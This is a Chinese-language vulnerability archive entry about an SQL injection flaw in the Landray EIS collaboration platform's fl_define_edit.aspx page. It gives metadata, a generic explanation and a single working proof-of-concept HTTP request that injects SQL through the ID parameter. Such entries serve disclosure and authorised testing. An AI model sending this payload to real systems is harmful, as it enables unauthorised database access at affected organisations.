---
title: 蓝凌智慧协同平台 fl_define_edit.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 蓝凌
product: 蓝凌智慧协同平台
published: '2025-01-09'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/1258ca95-2513-49e9-b67e-7b8458c650f0
biupoc_url: https://poc.biu.life/ti/W3MBJJLzSzYDyXRt37KxwWfpqK4lO9JCYsLDAOy5Ka3pFh0IGMm5a9e6Z5BQpP75zmf-yvGehqTNekB3D6Xxtwml9b2ymlocIfaEj_HuBd_8OyfhPaZe
references:
- https://mrxn.net/jswz/landray-eis-fl_define_edit-sqli.html
- https://www.secevery.com/toBugInfo?id=1877292953808715777
- https://mrxn.net/tag/%E8%93%9D%E5%87%8C
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0%E5%A4%9A%E4%B8%AA%E6%8E%A5%E5%8F%A3SQL%E6%B3%A8%E5%85%A5.md
- https://github.com/Mr-xn/Penetration_Testing_POC
---

# 蓝凌智慧协同平台 fl_define_edit.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/W3MBJJLzSzYDyXRt37KxwWfpqK4lO9JCYsLDAOy5Ka3pFh0IGMm5a9e6Z5BQpP75zmf-yvGehqTNekB3D6Xxtwml9b2ymlocIfaEj_HuBd_8OyfhPaZe) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：蓝凌智慧协同平台
- **收录日期**：2025-01-09
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /flow/fl_define_edit.aspx?ID=1%20and%201<CHAR(98)%2BCHAR(99)-- HTTP/1.1
```

独立文件：[`pocs/2025/2025_蓝凌智慧协同平台-fl-define-edit-aspx-sql注入漏洞.http`](../../pocs/2025/2025_蓝凌智慧协同平台-fl-define-edit-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/1258ca95-2513-49e9-b67e-7b8458c650f0
- https://mrxn.net/jswz/landray-eis-fl_define_edit-sqli.html
- https://www.secevery.com/toBugInfo?id=1877292953808715777
- https://mrxn.net/tag/%E8%93%9D%E5%87%8C
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0%E5%A4%9A%E4%B8%AA%E6%8E%A5%E5%8F%A3SQL%E6%B3%A8%E5%85%A5.md
- https://github.com/Mr-xn/Penetration_Testing_POC
